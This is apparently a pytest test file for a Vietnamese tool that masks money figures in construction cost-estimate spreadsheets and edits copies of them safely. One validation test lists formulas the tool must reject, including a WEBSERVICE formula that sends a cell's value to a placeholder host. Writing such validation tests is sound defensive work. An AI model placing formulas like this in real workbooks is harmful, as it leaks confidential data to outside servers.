import hashlib
import json
import time
import zipfile

import pytest
from conftest import het_chu
from openpyxl import Workbook, load_workbook
from openpyxl.styles import Font, PatternFill
from openpyxl.worksheet.table import Table

from che_ho_so import viec
from che_ho_so.kho import Kho, LoiChe, che, ma_cua, thanh_so, tim_het

DON_GIA = [(85000, 62001, 73001), (1250000, 450000, 18750), (85.125, 12.5, 999)]


@pytest.fixture
def du_toan(du_an):
    """Sát mẫu thật: tên bảng gộp hết chiều rộng, tiêu đề hai dòng, Đơn giá gộp trên VL, NC, M."""
    w = Workbook()
    s = w.active
    s.title = "Chi tiết"
    s["A1"] = "BẢNG CHI PHÍ XÂY DỰNG"
    s.merge_cells("A1:H1")
    s["A2"] = "CÔNG TRÌNH: RIVERA HOA NẮNG"
    for o, v in zip("ABCDEH", ("STT", "Công tác", "ĐVT", "Khối lượng", "Đơn giá", "T.Tiền")):
        s[f"{o}4"] = v
    s.merge_cells("E4:G4")
    s["E5"], s["F5"], s["G5"] = "VL", "NC", "M"
    for i, (v, n, m) in enumerate(DON_GIA):
        r = 6 + i
        s[f"A{r}"], s[f"B{r}"], s[f"C{r}"], s[f"D{r}"] = i + 1, ["Bê tông móng", "Cốt thép", "Ván khuôn"][i], "m3", [245.6, 1250000, 12][i]
        s[f"E{r}"], s[f"F{r}"], s[f"G{r}"], s[f"H{r}"] = v, n, m, f"=D{r}*(E{r}+F{r}+G{r})"
        s[f"H{r}"].font, s[f"H{r}"].fill = Font(color="FF0000"), PatternFill("solid", fgColor="FFFF00")
    s["B9"], s["H9"] = "Dự phòng", "=85000*1.1+SUM(H6:H8)*0.05"
    s["J6"] = 777123
    t = w.create_sheet("Tổng hợp")
    t["A1"], t["B1"] = "Tổng", "='Chi tiết'!H9"
    w.save(du_an / "ho-so-goc" / "chi-tiet.xlsx")
    return du_an


def test_sheet_co_tien_thi_giau_moi_so(du_toan):
    r = viec.doc_excel(du_toan, "chi tiet")["noi_dung"]
    for v in ("85000", "85.000", "62001", "62.001", "73001", "450000", "18750", "85,125", "12,5", "999", "777"):
        assert v not in r, v
    assert "245" not in r and "A: 2 " in r and "=#*#+SUM(H6:H8)*#" in r and "CHI PHÍ XÂY DỰNG" in r
    assert "RIVERA" not in r and "=D6*(E6+F6+G6)" in r


@pytest.mark.parametrize("dau,v", [("KL x ĐG", 1234567), ("Khối lượng thực hiện (triệu đồng)", 473.25), ("Loại cao cấp", 45.1), ("Qty", 12), ("Khối lượng", 473250000)])
def test_cot_ten_la_khong_lo(du_an, dau, v):
    w = Workbook()
    for h in (["STT", "Tên", dau, "Amount"], [1, "Gạch", v, 5], [None, "Giá trị hợp đồng", 88.5, None]):
        w.active.append(h)
    w.save(du_an / "ho-so-goc" / "la.xlsx")
    r = viec.doc_excel(du_an, "la")["noi_dung"]
    assert "2 | A: 1 | B: Gạch | C: # | D: #" in r and "88" not in r


def test_bang_chi_co_khoi_luong_thi_hien(du_an):
    w = Workbook()
    for h in (["STT", "Cấu kiện", "Khối lượng (kg)", "Loại cao cấp"], [1, "Thép D16", 1250000, 45.1]):
        w.active.append(h)
    w.save(du_an / "ho-so-goc" / "la.xlsx")
    assert "C: 1_250_000 | D: #" in viec.doc_excel(du_an, "la")["noi_dung"]


def test_so_trong_ghi_chu(du_an):
    w = Workbook()
    for h in (["Tên", "Đơn giá", "Ghi chú"], ["Gạch M300 đá 1x2 theo TCVN 5574:2018 năm 2026", 5, "tăng từ 480 lên 520"]):
        w.active.append(h)
    w.save(du_an / "ho-so-goc" / "la.xlsx")
    assert "A: Gạch M300 đá 1x2 theo TCVN 5574:2018 năm 2026 | B: # | C: tăng từ # lên #" in viec.doc_excel(du_an, "la")["noi_dung"]


def test_tim_khong_do_duoc_so_dang_che(du_an):
    w = Workbook()
    w.active.append(["Ghi chú: còn nợ 473.250.000 đồng"])
    w.save(du_an / "ho-so-goc" / "la.xlsx")
    assert viec.doc_excel(du_an, "la", tim="473")["so_dong"] == 0 and viec.doc_excel(du_an, "la", tim="con no")["so_dong"] == 1


def test_tong_quan_khong_lo(du_toan):
    r = viec.doc_da_che(du_toan, "chi tiet")
    assert [s["dong_cuoi"] for s in r["sheet"]] == [9, 1] and r["sheet"][0]["cot_hien_so"] == []
    assert "RIVERA" not in het_chu(r) and "62" not in het_chu(r)


def test_tim_dong(du_toan):
    r = viec.doc_excel(du_toan, "chi tiet", tim="cot thep")
    assert r["so_dong"] == 1 and r["noi_dung"].startswith("7 |")


def _sua(du_an, ds, ten="ket-qua-moi"):
    return du_an / viec.sua_excel(du_an, "chi tiet", ten, json.dumps(ds))["da_luu"]


def test_sua_tren_ban_sao_giu_dinh_dang(du_toan):
    goc = du_toan / "ho-so-goc" / "chi-tiet.xlsx"
    truoc = hashlib.sha256(goc.read_bytes()).digest()
    p = _sua(du_toan, [{"sheet": 1, "o": "H10", "gia_tri": "=SUM(H6:H9)"}, {"sheet": 1, "o": "B10", "gia_tri": "Tổng cộng"},
                       {"sheet": 1, "o": "H8", "gia_tri": "=ROUND(D8*(E8+F8+G8),0)"},
                       {"sheet": "Tóm tắt", "o": "A1", "gia_tri": "Mục"}, {"sheet": "Tóm tắt", "o": "B2", "gia_tri": "='Chi tiết'!H10"}])
    assert hashlib.sha256(goc.read_bytes()).digest() == truoc
    w = load_workbook(p)
    s = w["Chi tiết"]
    assert s["H10"].value == "=SUM(H6:H9)" and s["H8"].font.color.rgb == "00FF0000" and "E4:G4" in [str(x) for x in s.merged_cells.ranges]
    assert [s[f"E{r}"].value for r in (6, 7, 8)] == [85000, 1250000, 85.125]
    assert w["Tóm tắt"]["B2"].value == "='Chi tiết'!H10"
    with zipfile.ZipFile(goc) as a, zipfile.ZipFile(p) as b:
        assert a.read("xl/worksheets/sheet2.xml") == b.read("xl/worksheets/sheet2.xml")
        assert a.read("xl/theme/theme1.xml") == b.read("xl/theme/theme1.xml")


def test_tach_cong_thuc_chung(du_toan):
    """Excel thật ghi công thức kéo xuống ở dạng chung; openpyxl không tự tạo dạng này nên dựng bằng tay."""
    p = du_toan / "ho-so-goc" / "chi-tiet.xlsx"
    with zipfile.ZipFile(p) as z:
        tep = {i.filename: z.read(i) for i in z.infolist()}
    x = tep["xl/worksheets/sheet1.xml"].decode()
    x = x.replace("<f>D6*(E6+F6+G6)</f>", '<f t="shared" ref="H6:H8" si="0">D6*(E6+F6+G6)</f>')
    for r in (7, 8):
        assert f"<f>D{r}*(E{r}+F{r}+G{r})</f>" in x
        x = x.replace(f"<f>D{r}*(E{r}+F{r}+G{r})</f>", '<f t="shared" si="0"/>')
    tep["xl/worksheets/sheet1.xml"] = x.encode()
    with zipfile.ZipFile(p, "w") as z:
        for k, v in tep.items():
            z.writestr(k, v)
    s = load_workbook(_sua(du_toan, [{"sheet": 1, "o": "H6", "gia_tri": "=D6*E6"}]))["Chi tiết"]
    assert [s[f"H{r}"].value for r in (6, 7, 8)] == ["=D6*E6", "=D7*(E7+F7+G7)", "=D8*(E8+F8+G8)"]


@pytest.mark.parametrize("o,v,loi", [
    ("F4", "x", "vùng gộp"), ("H10", '=WEBSERVICE("http://a.b/?"&H6)', "gửi dữ liệu"), ("H10", '=HYPERLINK("http://a.b")', "gửi dữ liệu"),
    ("H10", "=[khac.xlsx]Sheet1!A1", "gửi dữ liệu"), ("H10", "='Không có'!A1", "sheet không có"), ("H10", "=SUM(H6:H9", "ngoặc|cú pháp"),
    ("H10", "=UNIQUE(B6:B8)", "mảng động"), ("H10", "=[SO_TIEN_99]*2", "không tồn tại"), ("H0", 1, "không hợp lệ"),
    ("H10", "=F6*1,08", "Dấu phẩy"), ("H10", "=SUM(F6;F7)", "chấm phẩy|cú pháp|địa chỉ"), ("H10", "=D6*", "cú pháp"), ("H10", "=D6**E6", "cú pháp"), ("H10", "=VLOOKUP(F6)", "đối số"),
    ("H10", "=IF(A6,1,2,3)", "đối số"), ("H10", "=TINHTONG(F6)", "không nhận ra"), ("H10", "=TenLa*2", "không nhận ra"), ("H10", "=H10+1", "chính ô"), ("H10", "a" * 40000, "32.000"),
])
def test_tu_choi_sua_nguy_hiem(du_toan, o, v, loi):
    with pytest.raises(LoiChe, match=loi):
        _sua(du_toan, [{"sheet": 1, "o": o, "gia_tri": v}])
    assert not list((du_toan / "ket-qua").iterdir())


def test_khong_sua_tieu_de_table(du_an):
    w = Workbook()
    s = w.active
    for h in (["Mã", "Tên"], ["a", "b"]):
        s.append(h)
    s.add_table(Table(displayName="B1x", ref="A1:B2"))
    w.save(du_an / "ho-so-goc" / "chi-tiet.xlsx")
    with pytest.raises(LoiChe, match="Table"):
        _sua(du_an, [{"sheet": 1, "o": "A1", "gia_tri": "x"}])
    _sua(du_an, [{"sheet": 1, "o": "A2", "gia_tri": "x"}])


def test_nam_nghin_dong(du_an):
    w = Workbook()
    s = w.active
    s.append(["STT", "Tên công tác", "ĐVT", "KL", "ĐG vật liệu", "ĐG nhân công", "Thành tiền"])
    for i in range(5000):
        s.append([i + 1, f"Đổ bê tông cấu kiện {i} đá 1x2 mác 300", "m3", i % 97 + 0.5, 1000003 + i, 200003 + i, f"=D{i + 2}*(E{i + 2}+F{i + 2})"])
    w.save(du_an / "ho-so-goc" / "lon.xlsx")
    t = time.time()
    r = viec.doc_da_che(du_an, "lon")
    assert time.time() - t < 10 and r["sheet"][0]["dong_cuoi"] == 5001
    t = time.time()
    r = viec.doc_excel(du_an, "lon", tim="cau kien 4999")
    assert time.time() - t < 2 and r["so_dong"] == 1 and "1005002" not in r["noi_dung"]
    viec.sua_excel(du_an, "lon", "x", json.dumps([{"sheet": 1, "o": "G5002", "gia_tri": "=SUM(G2:G5001)"}]))


@pytest.mark.parametrize("f", ["=SUM(F6:F8)", "=-F6+(F7-F8)*1.08", "=IF(AND(F6>1,F7<>2),\"Có, đủ\",\"\")", "=ROUND(SUMIFS('Chi tiết'!F:F,'Chi tiết'!C:C,\"m3\"),0)", "=TODAY()", "=50%*F6", "=IFERROR(INDEX($F$6:$F$8,MATCH(\"x\",B6:B8,0)),0)", "=F6&\" đ\""])
def test_cong_thuc_dung_van_ghi_duoc(du_toan, f):
    assert load_workbook(_sua(du_toan, [{"sheet": 1, "o": "H10", "gia_tri": f}]))["Chi tiết"]["H10"].value == f


@pytest.mark.parametrize("v,so", [("85,125", None), ("1.250 tỷ", None), ("85,125 đồng", 85125), ("-45.000.000", -45000000), ("1 250 450 000", 1250450000),
                                  ("1.234.567,5", 1234567.5), ("1234,567", 1234.567), ("18.750", 18750), ("12,500,000", 12500000)])
def test_so_khong_doan(v, so):
    assert thanh_so(v) == so


def test_hai_so_khac_nhau_hai_ma():
    b = {"ma": {}, "khong_che": []}
    assert len({ma_cua(b, "SO_TIEN", v) for v in ("1.234.567,5", "12.345.675", "1.234.567", "1234,567")}) == 4
    assert ma_cua(b, "SO_TIEN", "1,234,567") == ma_cua(b, "SO_TIEN", "1.234.567")


def test_luu_excel_so_am_va_so_thu_tu(du_an):
    with Kho(du_an).mo() as b:
        ma, mo_ho = ma_cua(b, "SO_TIEN", "45.000.000"), ma_cua(b, "SO_TIEN", "85,125")
    k = viec.luu_excel(du_an, "x", json.dumps({"Bảng": [["STT", "Tiền"], ["1.10", f"-{ma}"], ["1.2", "=SUM(B2:B2)"]]}))
    s = load_workbook(du_an / k["da_luu"])["Bảng"]
    assert s["A2"].value == "1.10" and s["B2"].value == -45000000
    with pytest.raises(LoiChe, match="hàng nghìn"):
        viec.luu_excel(du_an, "x", json.dumps({"B": [[mo_ho]]}))
    with pytest.raises(LoiChe, match="31 ký tự"):
        viec.luu_excel(du_an, "x", json.dumps({"Tháng 1/2027": [["a"]]}))
